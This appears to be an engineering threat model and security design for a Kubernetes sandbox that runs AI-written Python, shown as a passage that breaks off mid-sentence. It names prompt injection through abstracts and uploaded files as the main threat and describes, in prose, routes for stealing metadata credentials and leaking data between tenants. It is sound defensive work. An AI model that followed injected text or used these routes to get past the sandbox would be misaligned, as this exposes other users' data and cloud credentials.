# Code execution: threat model and security design

The model authors Python; that Python runs somewhere and reads suite data. This document
decides **where it runs, what it can reach, what credential it carries, and who can invoke
it**, and records the residual risk. Where a decision was a judgement call, the alternative
and its trigger condition are here so a later change is a decision rather than a rediscovery.

**The code is the source of truth for how, and this document for why.** The tables marked
*generated* are rewritten from the code by `scripts/gen-doc-blocks.py`; do not edit them by
hand. Everything else should explain a choice, not restate a value the code already computes —
`sandbox/supervisor.py`, `k8s/deployments/sandbox.yaml` and
`k8s/network-policies/sandbox-policy.yaml` are where the mechanisms live.

**The SDK's public function list is not a containment boundary.** A script that imports the
SDK reaches every method of the `ToolExecutor` the image ships, through
`GeneticsClient._executor` — the underscore is curation, not enforcement — and httpx is
present regardless, since it is the SDK's own transport. A script can call anything the egress
policy permits, whether or not the SDK wraps it. "Absent from the SDK" never means
"unreachable"; section 3 is what makes a target unreachable, with one target it is not written
to cover (link-local 169.254.169.254 — measured unreachable from the pod, but the defence that
carries the weight there is the node pool's `GKE_METADATA` mode and the missing Workload
Identity binding, not the policy).

**What the image contains is a different question from what a script can reach, and only the
first one is settled here.** `genetics_mcp_server/tools/orchestration.py` — the `run_analysis`
gateway, the identity it refuses to dispatch without, and the artifact authorization model —
subclasses the executor rather than being part of it, so it is outside the import closure and
the build deletes it. The reason is the one `prune_venv.py` gives for the whole prune: that
code cannot run in the image (it imports modules the image does not have) and the SDK
does not need it, so shipping its source only hands a prompt-injected script something to
read. It is **not** an access control and must not be cited as one.

**Threat actors, in the order they matter:**

1. **A prompt-injected model.** Tool results, attached images, an uploaded file's preview and whatever a script
   prints from the file enter the model's context. A hostile string in a phenotype description, a Europe PMC abstract or an uploaded
   TSV can cause the model to author a malicious script. This is the primary actor: it needs
   no attacker access to the cluster and no compromised account.
2. **An authorized user acting maliciously.** Access is gated by the oauth2-proxy allow-list,
   so this is an insider, not an anonymous attacker.
3. **Anyone who can reach mcp-server.** mcp-server is not behind oauth2-proxy and accepts four
   bearer paths. Its reachability is materially broader than the browser's, which is why
   section 5 exists.

---

## 1. Why in-process execution is unacceptable

chat-backend has no in-process execution path: no tool runs `python3`, `Rscript` or `bash` as
a subprocess of the chat-backend process, and no flag provides one. What follows is why such a
path cannot be made safe, and it is the requirements list for everything below.

**chat-backend runs as root** with the `chat-data` PVC mounted at `/data`. That PVC holds
`chat_history.db` (every conversation in the deployment, all users) and `llm_config.db`
(user-authored prompt text, fed back into the system prompt). A script running there can read
every other user's conversations and can *write* prompt text that will later be prepended to
somebody else's chat — a persistence primitive, not just a read.

**A process-local control cannot bound a process-local script.** That path scrubbed the child's
environment against an allow-list, which was itself the fix for a deny-list that had missed
`INTERNAL_API_SECRET` and the internal service URLs. The allow-list was the correct fix for the
leak and still no boundary: it applied inside the same process, uid, network namespace and
mounted PVC as the credential it was hiding, so a script could read `/proc/self/environ` of any
sibling or open `/data/chat_history.db` directly and meet neither control. The interpreter list
included `bash`, and nothing else was enforced beyond a 30-second timeout.

**Decision.** In-process execution is not a rollout toggle for this feature; it is deleted, so
there is no switch to flip and no path for a future default to turn back on. Code execution
lives in a separate pod, in a separate node pool, with a separate identity, reached over HTTP
from chat-backend only. What survives in `sandbox_tools.py` is file *reading* for subagents,
and its `_validate_path` logic is reused by `read_artifact` — but inside the sandbox pod,
against a `/scratch/<id>/artifacts` allow-list, never against chat-backend's
`SUBAGENT_ALLOWED_PATHS`.

---

## 2. Isolation boundary

The **suite baseline** is what the suite's own service containers set:
`allowPrivilegeEscalation: false`, `capabilities.drop: ["ALL"]`, `RuntimeDefault` seccomp, and
`runAsNonRoot` on several. It is not a cluster-wide property — `docs/project-spec.md` →
Security holds the authoritative per-workload list. The sandbox must exceed it, because it is
the only workload in the cluster that executes attacker-influenceable code by design.

### What the pod declares

<!-- BEGIN GENERATED: pod -->

| field | value |
|---|---|
| runtimeClassName | `gvisor` |
| replicas / strategy | 1 / `Recreate` |
| serviceAccountName | `sandbox` |
| automountServiceAccountToken | `false` |
| enableServiceLinks | `false` |
| dnsPolicy | `None` |
| hostAliases | ${DB_API_CLUSTER_IP} → db-api db-api.genetics db-api.genetics.svc db-api.genetics.svc.cluster.local, ${RESULTS_API_CLUSTER_IP} → results-api results-api.genetics results-api.genetics.svc results-api.genetics.svc.cluster.local |
| uid / gid | runAsUser 65532, runAsGroup 65532, fsGroup 65532, runAsNonRoot `true` |
| readOnlyRootFilesystem | `true` |
| allowPrivilegeEscalation | `false` |
| capabilities | drop ALL, no add |
| seccompProfile | `RuntimeDefault` |
| resources | requests cpu 500m, ephemeral-storage 1Gi, memory 1Gi; limits cpu 1500m, ephemeral-storage 2Gi, memory 3Gi |
| volumes | scratch (emptyDir, sizeLimit 512Mi) |
| probes | readinessProbe |
| command / args | `['/genetics/supervisor.py']` |
| terminationGracePeriodSeconds | 130 |
| tolerations | sandbox.gke.io/runtime=gvisor:NoSchedule |
| nodeSelector | workload=sandbox |

<!-- END GENERATED: pod -->

Four of those need their reason stated, because the value alone does not carry it:

- **The service account is the whole metadata story.** A dedicated KSA `sandbox` with **no
  Workload Identity binding**, on a node pool in `GKE_METADATA` mode with a dedicated node
  service account. Most of the suite uses `serviceAccountName: genetics-suite`, which
  `terraform/iam.tf` binds to a GSA holding BigQuery, GCS and Artifact Registry roles; if the
  sandbox used it, a three-line script hitting the metadata server would obtain those
  credentials directly and every other control here would be decoration.
  `automountServiceAccountToken: false` is **not** part of that guarantee — it defends the
  Kubernetes API server and does nothing against the metadata server, which is reached over
  the network and needs no mounted token.
- **One `emptyDir` and no PVC, ever, and the pod declares no `/tmp`.** `chat-data` is the crown
  jewels (section 1). A temp directory that outlives an execution is a sequential
  cross-conversation channel, because with one replica and concurrency 1 successive users are
  *guaranteed* to share the pod. **Declaring no volume does not remove one**: gVisor supplies
  `/tmp` and `/dev/shm` itself, mode 1777, whatever the pod spec says, and on staging a marker
  written by one execution was read by the next. So the wipe is the design rather than a
  contingency — the supervisor empties both **before every fork** (`wipe_shared_tmpfs`, whose
  docstring carries the edge cases), and the per-execution `TMPDIR`, `HOME` and `MPLCONFIGDIR`
  under `/scratch/<id>` keep its own path out of them in the first place. An entry it cannot
  remove does **not** abort the execution — one undeletable file would otherwise be a permanent
  outage for everyone behind it on a single-replica pod — so the whole of the mitigation is that
  somebody hears about it, and the survivor line goes to **stderr**. That is deliberate rather
  than incidental: everything this pod writes through `logging` lands on stdout, which GKE
  grades `INFO`, and `scripts/monitor/alerter.py` only fetches `severity >= WARNING`, so the
  same line through `LOG.error` would be a record nobody can ever read. The `emptyDir`'s
  `sizeLimit` is the artifact-plus-per-execution-directory budget and **not** a temp budget:
  bytes written outside `/scratch` are the sentry's memory, not the volume's — see "What
  actually bounds the sandbox's storage" below. Mounting bounded `emptyDir`s at those two paths
  was offered and declined: it would make their exhaustion a kubelet eviction like `/scratch`'s,
  at the price of rewriting this invariant from one volume to three.
- **`enableServiceLinks: false`.** Kubernetes otherwise injects `<SERVICE>_SERVICE_HOST`/`_PORT`
  for every Service in the namespace — the whole internal inventory and its ClusterIPs, handed
  to untrusted code for free. Nothing in the egress allow-list becomes reachable through them,
  but the disclosure is gratuitous.
- **`dnsPolicy: None` pointed at loopback.** The resolver must not be a sink, and a *stall* is
  the failure shape to avoid. `ClusterFirst` writes kube-dns into `/etc/resolv.conf` and gets
  exactly that stall against an egress policy that drops 53/UDP; loopback turns it into an
  immediate `ECONNREFUSED`. It is a second line — `/etc/nsswitch.conf` ordering and
  `hostAliases` do the work, and the egress policy is what denies the network.

`strategy: Recreate` and the absence of a `livenessProbe` are availability decisions with a
security edge: a rolling update would put a second sandbox pod on a pool pinned at one node and
break "one execution at a time" from per-pod to per-cluster, and a liveness probe racing a
legitimate long execution restarts the pod and kills the script the wall clock already handles.

**`args:` rather than a `CMD` in the image.** The image's ENTRYPOINT is the bare interpreter
and the manifest supplies the script path. Keeping the default *out of the image* is what keeps
the failure loud: with no `CMD`, a manifest that loses its `args:` starts `python3` with no
script and CrashLoopBackOffs behind a `kubectl apply` that returned 0. `scripts/deploy.sh`
refuses to apply the file unless the container named `sandbox`, in the Deployment named
`sandbox`, declares a non-empty `command:` or `args:` — parsed with PyYAML rather than grepped,
and failing closed on a file it cannot read.

**Deploy-time gates, all of which exist because a `kubectl apply` that returns 0 is not
evidence.** `build-all.sh` exits non-zero when it skipped the sandbox image and the
deployment's tfvars enables the sandbox; `deploy.sh` verifies the image exists in Artifact
Registry before applying (a definite `NOT_FOUND` is fatal, an unanswerable query is a warning —
inability to answer is not evidence of absence); and the apply is skipped entirely unless
`ENABLE_SANDBOX=true`, derived from `sandbox_pool_enabled` in tfvars rather than being a second
switch, and refused outright if no node carries `workload=sandbox`. Those refusals live in a
preflight that runs *before the first apply*, not in the manifest loop where an `exit 1` would
leave every other manifest applied and every rollout unrolled.

**`SANDBOX_URL` on chat-backend has no default and is not optional.** `SANDBOX_ENABLED` says a
sandbox exists; `SANDBOX_URL` says where. The old `http://127.0.0.1:8080` fallback was removed
because on a dev machine that address is db-api — a real, authenticating service that answers
*something* rather than refusing — and in the cluster it is chat-backend's own pod. An unset
value now raises `SandboxNotConfigured` at client construction. The manifest ships the address
unconditionally, even while `SANDBOX_ENABLED` is false, so flipping the flag is the only change
the enabling deploy makes.

### The uid choice: one shared uid, and it is forced

The supervisor and the child both run as uid 65532. The alternative — a distinct child uid —
needs `setuid` before the fork, a `chown` of `/scratch/<id>`, and a `chown` of the token file,
and with `capabilities.drop: ["ALL"]` the container holds no `CAP_SETUID`, `CAP_SETGID` or
`CAP_CHOWN`: `setuid(65533)` and `chown(65533)` were measured returning `EPERM`. Taking it
would mean adding those capabilities back to the one workload that executes
attacker-influenceable code by design.

Three costs follow, and all three are load-bearing elsewhere in this document:

- **`RLIMIT_NPROC` is not a per-execution control.** It is per *real uid* across the pid
  namespace, so a child forking to its limit also stops the supervisor forking — the fork bomb
  takes out the supervisor instead of being contained. The supervisor watches the child's
  process group instead; the kubelet's `pod_pids_limit` is the outer backstop, not a
  substitute.
- **The token file is within the child's same-uid reach.** `/proc/<pid>/environ` is readable by
  any process at the same uid, and mode `0600` on a supervisor-owned file excludes neither the
  child nor any helper it spawns. The mitigation is lifetime, not permissions (section 4).
- **The pre-fork wipe of `/tmp` and `/dev/shm` depends on it.** Both are sticky (mode 1777), so
  only an entry's owner may unlink it. Sharing the uid is what lets `wipe_shared_tmpfs` remove
  what the last execution wrote; a distinct child uid would make that wipe **partial and
  silent**, reopening the cross-execution channel section 2 closes. Anyone implementing a
  distinct uid has to solve this as well as the two above.

The image still *advertises* a second uid (`SANDBOX_CHILD_UID=65533`) in `/etc/passwd`.
Nothing can switch to it, `build-checks.py` keeps the entry consistent with the variable, and
the supervisor must not fork against it.

### gVisor, on its own node pool

`runtimeClassName: gvisor` on a dedicated, pinned one-node pool with a taint only this pod
tolerates. The pool exists for three reasons that a shared pool cannot give: per-pod pid limits
are a **kubelet** setting rather than a pod-spec field; the node service account is
node-scoped, so a sandbox node cannot carry the suite's GSA; and a gVisor escape then reaches a
node whose identity is logging, monitoring and registry-pull rather than BigQuery and GCS.

`GKE_METADATA` mode on the pool is unconditional, which requires the cluster's
`workload_identity_config` to be unconditional too — without it the pool is rejected **at
apply, not at plan**.

### Per-execution and pod-wide bounds

Every number below is read out of `sandbox/supervisor.py`; the reasoning for each is at its
constant. Nothing here is configurable at runtime.

<!-- BEGIN GENERATED: limits -->

| bound | value | enforced by |
|---|---|---|
| wall clock | 60s default, 120s ceiling | `_watchdog`, per execution; over the ceiling is rejected, never clamped |
| kill grace | 2s | SIGTERM to the child's process group, then SIGKILL |
| memory (child) | 2560 MiB | `RLIMIT_AS`, soft and hard, applied by the child to itself; 512 MiB of the pod's 3072 MiB is left as supervisor headroom |
| pid budget | 32 | supervisor-side watch on the child's process group, not `RLIMIT_NPROC` |
| pipe cap | 8 MiB | the reader stops and kills the child's group |
| returned output | 32 KiB head + 32 KiB tail | elision marker between them, additional to the budget |
| artifacts, per execution | 64 MiB / 1024 entries | polled; over it the execution is killed and `_retain` trims back to the quota |
| execution directory | 192 MiB / 20000 entries | the whole of `/scratch/<id>`, artifacts included |
| retained artifacts | 256 MiB | oldest-first eviction across completed executions |
| retained supervisor state | 4 MiB | digest maps and retention rows; the second ceiling eviction fires on |
| /scratch aggregate | 480 MiB | backstop 32 MiB under the emptyDir `sizeLimit` of 512 MiB |
| retention | 300s | a floor, not an instant: the reaper polls every 30s, and the ceilings above can evict earlier |
| artifact read | 512 KiB | plaintext, not the file: a sealed file is allowed 28 bytes more on disk |
| audit stream | 4 KiB/record, 1 MiB/execution, 100 records/s (burst 200) | every one applied on the read end, per execution |
| queue | depth 2, wait 120s | depth counts requests *waiting*; over either, `429` with `Retry-After: 60` |
| request body | 24 MiB | raw bytes on the wire; `code` separately at 256 KiB of UTF-8 |
| delivered inputs | 16 MiB each, 16 MiB per request, 4 inputs | decoded bytes, not the base64 on the wire; the body cap above is sized to carry them |
| request head | 64 KiB | request line and headers as one block |
| read deadlines | head 10s, body 10s, idle 65s | one deadline for the whole head; the idle bound closes silently |
| response body | 1 MiB | a backstop; every component is separately capped |
| SIGTERM drain | 125s | between max wall clock + grace and the manifest's `terminationGracePeriodSeconds` |

<!-- END GENERATED: limits -->

The image's `POLARS_MAX_THREADS=2` belongs with the memory bound. Each polars thread's glibc
malloc arena reserves address space that `RLIMIT_AS` counts, and the pin bounds that
reservation whatever CPU count the runtime exposes to polars: under runc polars follows the
cgroup quota, but under gVisor it sees the node's CPUs, not the quota. Measured in the
daly-staging sandbox: polars reported cpu_count 2 and thread_pool_size 2 at the 1500m limit,
and loading the gene-set bundle and running ORA over every collection peaked at 1.41 GB
VmSize.

Two of these are worth reading together, because they are the ones that interact badly.
Exceeding an `emptyDir` `sizeLimit` does not fail the write — **the kubelet evicts the pod**,
killing the in-flight script *and* destroying every retained artifact from every earlier
execution in the window. The per-execution quotas plus the retained ceiling are what keep the
aggregate under the cliff, and the aggregate check is a backstop that fires before the kubelet
does. The arithmetic is stated once, in the supervisor, above `ARTIFACT_QUOTA_BYTES`.

What that arithmetic does **not** prove: the reserve is a margin, not a bound. A poll can miss
a few hundred MiB of writes and a child that traps `SIGTERM` keeps writing for the grace
period. What bounds those is how fast the writer is stopped and `_retain` deleting what the
overshoot produced. The steady state is exact; a hostile burst's transient peak is not.

### What actually bounds the sandbox's storage, and how it dies

Three writable paths, two mechanisms — and reading the first one's `statvfs` is how you get the
second one wrong. All of the below was measured against the live staging pod.

**`/scratch` — the `emptyDir`, and its `sizeLimit` binds.** From inside the container it looks
unbounded: gVisor serves it as a **sentry-internal tmpfs**, so the mount is a plain tmpfs rather
than a gofer mount, its root is `0:0` mode 1777, and `statvfs` answers with the sentry's
no-limit sentinel (~8 EiB). **Do not read that as "no limit".** The sentry backs that tmpfs with
a **single filestore file inside the host `emptyDir` directory**, so the kubelet counts every
byte the container writes — 128 MiB written as two files was reported as `usedBytes`
134217728 with `inodesUsed` 2, the directory plus that one file — and the eviction above is
enforced exactly. Deletion releases host bytes as well (the filestore is hole-punched), which is
what makes the supervisor's retention trims reduce kubelet-observed usage and not merely its own
accounting. None of it is charged to `limits.memory`.

Two consequences of that mechanism belong here, because from inside the container each looks
like a defect: the pod's `fsGroup` is **inert** for this volume — the kubelet chowns a host
directory the container never sees, and mode 1777 on the sentry's tmpfs is what a non-root uid
actually writes through — and the container's `/scratch` tree is **invisible on the host**,
where only the filestore file appears.

**`/tmp` and `/dev/shm` — supplied by the runtime, bounded only by the pod's memory limit.**
Neither appears in the pod spec, neither can be taken out of it, and both are mode 1777. Their
`statvfs` advertises a figure derived from the **node's** physical RAM, unrelated to any pod
limit and larger than the whole pod may use, so it never binds. **They are one pool**: filling
either exhausts both, and `statvfs` will not show that — accounting is per mount and blind to
the shared backing, so one mount's advertised free space sits frozen while the other's falls.
What bounds them is the pod's `limits.memory` in the table above and nothing else, which is why
the supervisor wipes them before every fork rather than trying to budget them.

**Past that pool the signature is not `OOMKilled`.** The **host** OOM killer takes the runsc
**sentry**, not a process inside the container's cgroup, so the container reports
`lastState.terminated` with `reason: Error` and `exitCode: 128`, alongside a `SandboxChanged`
event. An operator grepping for `OOMKilled` will not find the incident; `SandboxChanged` and
that exit code are what to search on. Recovery is a fresh sandbox within seconds.

**Whether `/scratch` survives that restart is unknown**, and no doc here should be read as
saying it does. The sentry is recreated, so its filestore file most likely is too, which would
mean retained artifacts do **not** survive a container restart the way a normal `emptyDir`'s
contents would. Both restarts observed during the measurement had a near-empty `/scratch`, so
there was no signal either way. Until someone measures it, treat a restart as losing the
retention window — which is what `read_artifact` already answers for anyway, with a `404`.

### Concurrency, and what it does not remove

One execution at a time, queued beyond that, at one replica. Measured peak is 23 chat turns an
hour, so queueing costs nothing.

**It does not remove cross-user co-tenancy inside the pod.** It bounds what runs at the same
*instant*; the co-tenancy is in the **queue** (other users' requests held in the supervisor
while one executes) and in the **retention window** (completed executions' directories, and the
address space they left behind). Three routes between tenants were demonstrated, and their
status differs:

| route | status |
|---|---|
| supervisor memory — a forked child reading another user's tokens and source out of inherited pages, by module global, frame walk, `gc.get_objects()` and a raw `/proc/self/mem` scan | **closed**, by the fork server: the process that forks has never held a token, a request body or anyone's source code |
| `/scratch` — reading and writing another execution's artifacts at the shared uid | **integrity closed** (the manifest's digests, re-checked on the way out); **reading closed between executions** (retained artifacts are sealed) and **open within one** |
| a `setsid()` descendant that outlives its execution | **bounded across executions** (the fork server is a child subreaper and sweeps by parentage, four chain levels per execution) and **open within one**; unverified under gVisor, which implements `prctl` in the sentry |

The fork server is the load-bearing one, so its property is stated exactly: **the process that
calls `os.fork()` to make an execution child must never have held a token, a request body or
another user's source code.** Nothing reference-shaped can achieve that — Python strings are
immutable and freed objects stay in arenas that copy-on-write hands to the child, so `del`,
`__slots__` and overwriting all fail, which was measured. The only thing that works is never
letting the bytes into the process that forks. It is forked out of the supervisor after
`prewarm()` and before the first byte of the first request body is read; per execution it
receives one control message plus four descriptors and reads none of them.

Two mechanisms make "before the first byte" true, because the HTTP server is already serving
during startup: `_Handler._execute` refuses on `not SUPERVISOR.accepting()` **before**
`_read_body`, so no Python object is built, and `_HeaderBoundedReader` consumes only the
request head, so the body never leaves the kernel receive queue. Both were measured necessary —
with only the first, a body sharing a TCP segment with its headers was recoverable from a child
forked promptly after the 503.

### Rejected controls

| control | why not |
|---|---|
| A custom seccomp profile | `RuntimeDefault` under gVisor already means the sentry, not the host kernel, services the syscall. A bespoke profile is a maintenance surface that breaks scientific Python in ways that surface as an unreproducible script failure. |
| Per-view scoping of the sandbox token | The `scope` claim exists as a hook and only its presence is checked. Narrowing it means db-api learning which views an execution may read, which is a per-request policy store it does not have. |
| Requiring the sandbox token on all results-api routes | auth-gateway's `@api_bearer` location sends real users straight to results-api with no shared secret, so a blanket requirement 401s them. |
| A `PodDisruptionBudget` on the sandbox | Its pool is pinned at one node, so a blocking budget would stall every upgrade and repair of that node. See residual 6. |
| Streaming the `/execute` response | The head-and-tail cap is uncomputable until the stream ends, the manifest and the error object are only knowable at the end, and the model consumes the whole result in one turn regardless. |

### The image

Built from `sandbox/`, multi-stage: a venv assembled in a slim builder, pruned, byte-compiled
and copied into `gcr.io/distroless/python3-debian12:nonroot`. No shell, no package manager, no
`curl` — `bash` is absent from the filesystem rather than un-allow-listed. The builder must track the base image's CPython **minor** version, because the
final stage runs the distroless interpreter against the venv's site-packages.

The genetics SDK is not vendored: it is pip-installed `--no-deps` from a staged
genetics-mcp-server checkout at build time, so the sandbox and mcp-server cannot drift apart. A
bare `docker build sandbox/` fails without it, by design. `--no-deps` matters on its own —
genetics-mcp-server's dependency set contains `google-auth`, and `google.auth.default()`
resolves `metadata.google.internal` by name where the sandbox has no DNS.

`sandbox/build-checks.py` runs in the builder and asserts the **final** image's properties,
because the final stage has no shell and nothing can be checked after it is assembled: the
absent shell and package manager, `/etc/nsswitch.conf` ordering, the pruned SDK surface, the
advertised uids, the absence of placeholder schema docs, the house plot style resolving with
`text.usetex` off, the polars display settings — read out of the staged Dockerfile *and*
exercised by printing a twelve-column frame, so the check fails both if the setting is dropped
and if polars stops honouring it — and `GCE_METADATA_HOST` pinned to a literal address. That
last one is the branch a distribution-name check cannot see: polars links
`object_store`, a Rust GCS client that mints metadata tokens with no Python in the path.

**Gene sets are public, licensed data baked into the image** at `/genetics/genesets`
(`GENETICS_GENESETS_DIR`, root-owned, world-readable; the release is the
`com.fulltiltgenomics.gene-sets-release` label). Nothing in them is secret — the risk they carry
is a licence one: shipping a collection a deployment may not redistribute (KEGG, BioCarta, or
HPO where `profiles.<profile>.gene_set_licences` omits it). The host fetches and verifies the
pinned bundle (`scripts/stage-gene-sets.py fetch`); the builder drops every collection whose
SPDX licence the build's own `configs/datasets.yaml` does not allow for the build-arg profile —
not fetch's `policy.json`, which no checksum covers. `build-checks.py` then asserts the
filtered result rather than trusting the filter: the profile it was filtered for and its
release match the build; every collection in the data is in the manifest exactly once with an
allowed licence; no member row outlives its set; no set id, name or collection matches
KEGG/BioCarta after case and punctuation are dropped; the directory holds exactly the files
the manifest lists, with matching bytes and sha256; it is non-empty and world-readable; and it
is not a test fixture (a manifest with `"fixture": true` is refused unless the build passes
`GENESETS_ALLOW_FIXTURE=1`, which only a local build does — the `PLACEHOLDER` gate's
counterpart). One gap is accepted: the bundle's manifest certifies itself, so a manifest
rewritten together with a file passes every checksum; closing it needs the manifest's sha256
pinned beside `gene_sets.release`.

One of those checks reads source rather than running it, and the reason is the same one that
makes the prune worth doing at all. `import genetics_mcp_server.sdk` executes module bodies and
nothing else, so an import deferred into a method — the house style for adding capability to
these files — survives every runtime check here and in genetics-mcp-server, and then raises
`ModuleNotFoundError` at call time inside a container with no shell and no package manager.
A `from ddgs import DDGS` shipped that way. So the build also parses every file the image
carries and refuses an import of any top-level name outside the standard library and what pip
actually installed into the venv, at any nesting depth, `if TYPE_CHECKING` included — the file
names the module either way, which is the disclosure the prune exists to prevent. Reading the
resolved install rather than the requirement graph is what makes this answer for the image:
pip has already evaluated the environment markers by then, so nothing has to re-derive which
side of Python 3.11 a conditional requirement falls on.

<!-- BEGIN GENERATED: image -->

The final stage's environment, all of it:

- `CONFIG_PROFILE=${GENESETS_PROFILE}`
- `GCE_METADATA_HOST=169.254.169.254`
- `GENETICS_GENESETS_DIR=/genetics/genesets`
- `GENETICS_MPLCACHE=/genetics/mplcache`
- `GENETICS_PREWARM=/genetics/prewarm.py`
- `GENETICS_SCHEMA_DIR=/genetics/schema`
- `GENETICS_STUBS_DIR=/genetics/sdk`
- `MPLBACKEND=Agg`
- `POLARS_FMT_MAX_COLS=-1`
- `POLARS_FMT_MAX_ROWS=50`
- `POLARS_FMT_STR_LEN=100`
- `POLARS_MAX_THREADS=2`
- `POLARS_TABLE_WIDTH=-1`
- `PYTHONFAULTHANDLER=1`
- `PYTHONPATH=/opt/venv/lib/python3.11/site-packages`
- `PYTHONUNBUFFERED=1`
- `SANDBOX_CHILD_UID=65533`
- `SANDBOX_SHARED_GID=65532`
- `SANDBOX_SUPERVISOR_UID=65532`

`TMPDIR`, `HOME`, `MPLCONFIGDIR`, `XDG_CACHE_HOME` and `PYTHONPYCACHEPREFIX` are deliberately absent: they are per-execution and point inside `/scratch/<id>`, and a fixed path here would be exactly the cross-execution shared directory the redirect exists to prevent. The redirect keeps the supervisor's own path out of the runtime-supplied `/tmp` and `/dev/shm`; it does not remove those, and what keeps them from carrying bytes between tenants is the wipe before every fork (section 2).

`prune_venv.py` reduces the installed distribution to the SDK's import closure, and `build-checks.py` asserts the surviving set is exactly:

- `genetics_mcp_server/__init__.py`
- `genetics_mcp_server/sdk/__init__.py`
- `genetics_mcp_server/sdk/_mr_estimators.py`
- `genetics_mcp_server/sdk/_runner.py`
- `genetics_mcp_server/sdk/_structure_contract.py`
- `genetics_mcp_server/sdk/client.py`
- `genetics_mcp_server/sdk/enrichment.py`
- `genetics_mcp_server/sdk/errors.py`
- `genetics_mcp_server/sdk/linemodels.py`
- `genetics_mcp_server/sdk/mr.py`
- `genetics_mcp_server/sdk/plots.py`
- `genetics_mcp_server/sdk/structure.py`
- `genetics_mcp_server/tools/__init__.py`
- `genetics_mcp_server/tools/chembl.py`
- `genetics_mcp_server/tools/executor.py`
- `genetics_mcp_server/tools/sql_safety.py`
- `genetics_mcp_server/tools/uniprot.py`

plus `genetics.py`, the `import genetics` alias. Everything else the wheel installed is deleted — unimportable there for want of fastapi, but a prompt-injected script reads source, it does not import it. `pip`, `setuptools` and the venv's `bin/` go with it: `_distutils_hack`, `pip`, `pkg_resources`, `setuptools`, `wheel`.

<!-- END GENERATED: image -->

`sandbox/schema/` and `sandbox/stubs/` are the model's on-demand description of the data and of
the SDK, generated by `scripts/gen-sandbox-docs.py` from `configs/datasets.yaml` and the SDK
source and verified by `scripts/test-sandbox-docs.py`. They are generated rather than written
for the reason this document's own tables are: a transcribed schema inside a container image is
something nothing would ever notice going stale. Shipping the placeholders degrades silently —
`run_analysis` works, the pod is healthy, and the model reads a file that says it is not the
real documentation — so the build refuses while one is staged.

**The schema is no longer on-demand at all — it is in the system prompt.** On-demand went
through two states and neither worked. First the directories were named nowhere a model could
read them, so every column name was fetched over the network from a container that already held
the answer. Then the prompt named `$GENETICS_SCHEMA_DIR` and the one-file-per-view layout, and
the model did exactly as told: measured over benchmark run a08b371d, **32 of 138 `run_analysis`
scripts did nothing but `print(open(...))` a schema file**, 18 of 20 cases opened with one, and
together they were 658s of 4272s of model time. The round trip had changed source, not size.

So `gen-sandbox-docs.py` now writes the same rendered markdown to a **third** destination —
`genetics-mcp-server/src/genetics_mcp_server/schema_docs/`, resolved through the same
`--sdk-src` search that finds the SDK for the stubs — and chat-backend inlines all of it as one
`# BigQuery view reference` section, gated to exactly the surface that had been paying: one with
`run_analysis` and no `query_database`. `--check` covers that copy like the other two, so the
prompt cannot describe a column the image does not have. **This is a disclosure decision as much
as a cost one**: every view's columns, enumerable values, scan-pruning predicate (the base
table's partition and clustering columns, declared in `configs/datasets.yaml` and held to the
live table by `scripts/check-example-scans.py` at deploy time) and worked examples are now in
the context of every request on that surface, where before a script had to ask for a view by name.
The set disclosed is the same set — the image shipped every one of those files either way, readable by any
script — so nothing is reachable now that was not reachable before; what changed is that it
arrives unasked. The files stay in the image, because a script may still open one and the
`PLACEHOLDER` gate still guards both staged trees. The stubs are still reached through
`list_capabilities` rather than by path.

Both schema trees also carry a generated `_availability.json`: the known profiles and, for each
view with a `tables.<view>.profiles` gate, the profiles that may see it. Ungated views are not
listed. The generator's `filter_schema_docs(files, profile)` is the reference reading of it. It
drops a gated-off view's file and its README row, drops the json itself (because it names the
gated views), and fails closed: an unset or unknown profile sees no gated view.
`scripts/test-sandbox-docs.py` asserts that no file left after filtering, README and the
stubs included, names a hidden view or its base-table stem, for every profile.

The stub tree carries one too, keyed `functions`: the SDK functions `sdk/__init__.py` binds only
under some `CONFIG_PROFILE` values, copied out of its `_PROFILE_GATED` literal at generation
(`sandbox/stubs/_availability.json` is the list). The package reads that table at import and fails
closed the same way — no profile, no gated function bound or listed — so the stub is held to the
import surface rather than the other way round. `filter_stubs(files, profile)` drops a gated-off
function's def from `genetics.pyi`, its method from `client.pyi`, its name from the lists the
module docstring keeps, and the json. In an analysis-surface stub, a top-level def whose own
text names a hidden function is dropped whole and nothing else in the file changes. The
guarantee is about names and is exactly this: **no profile-hidden function's name appears
anywhere in the stubs that profile is shown.** It is not a guarantee about what the profile
can run or read about. A dropped def may still be named in its module's docstring, which is
not rewritten; the defs that stay in a surface stub may be of no use without the gated data;
and the surface modules' code ships in the image on every profile whatever its stubs say. A
module or class docstring that named a hidden function would break the guarantee rather than
be filtered, and the harness is what catches that: it asserts, with the filter's own
matcher, that no surviving stub names a hidden function, that every visible function's def
survives in `genetics.pyi` and `client.pyi`, and that each surface stub is its unfiltered
text minus exactly the top-level defs naming a hidden function — on the real table and on a
mutant that gates one more.

The sandbox's copies are filtered at build time, because its root filesystem is read-only at run
time. `stage_gene_sets` (`scripts/lib/env.sh`) runs `gen-sandbox-docs.py --emit-filtered
<config_profile>`, with the profile it also passes as `GENESETS_PROFILE`, into
`sandbox/.schema-profile/` and `sandbox/.stubs-profile/`, and the Dockerfile copies those trees
rather than `schema/` and `stubs/`. So `/genetics/schema` holds no gated-off view's file or
README row and `/genetics/sdk` no gated-off function's def, and neither holds an
`_availability.json`. The final stage also sets `CONFIG_PROFILE` from the same build arg, which
the sandbox child inherits, so the `genetics` a script imports binds exactly what its stub
describes; `sandbox/build-checks.py` asserts that line is present.
mcp-server's copy keeps the json and filters at import, and db-api refuses a gated-off view;
both read `CONFIG_PROFILE`, which `k8s/deployments/` gives db-api, chat-backend and mcp-server.

The ENCODE regulatory hub is the case where this decides what a deployment is told about at
all: its views and its SDK functions are gated to the daly profile (the `profiles` keys in
`configs/datasets.yaml`, the `_PROFILE_GATED` rows that `sandbox/stubs/_availability.json`
copies), so an image built for any other profile ships none of their schema files, README rows
or defs. What the shipped text discloses is public ENCODE and JASPAR annotation and
how to query it; nothing in it is per-user or secret. The disclosure that matters is the views'
existence, and that is what the gate withholds. db-api's `/schema` resource block is the one
surface that is not profile-filtered, so the `encode` resource is withheld from it by name
(genetics-results-db `docs/project-spec.md`, the `resources` paragraph under `/schema`).
Whether a daly deployment has the tables loaded is not a profile fact:
`ENCODE_REGULATORY_ENABLED` gates the chat tools and prompt blocks on it, but not the schema
files or the SDK functions, which follow the profile alone.

The hidden-name scan in `scripts/test-sandbox-docs.py` runs, for each profile, over what that
profile is shipped: the filtered schema tree and the stubs as `filter_stubs` leaves them. So a
gated SDK function's docstring may name the views it is gated with, since both disappear
together; an ungated view's description still may not, which is why `open_chromatin_v`'s
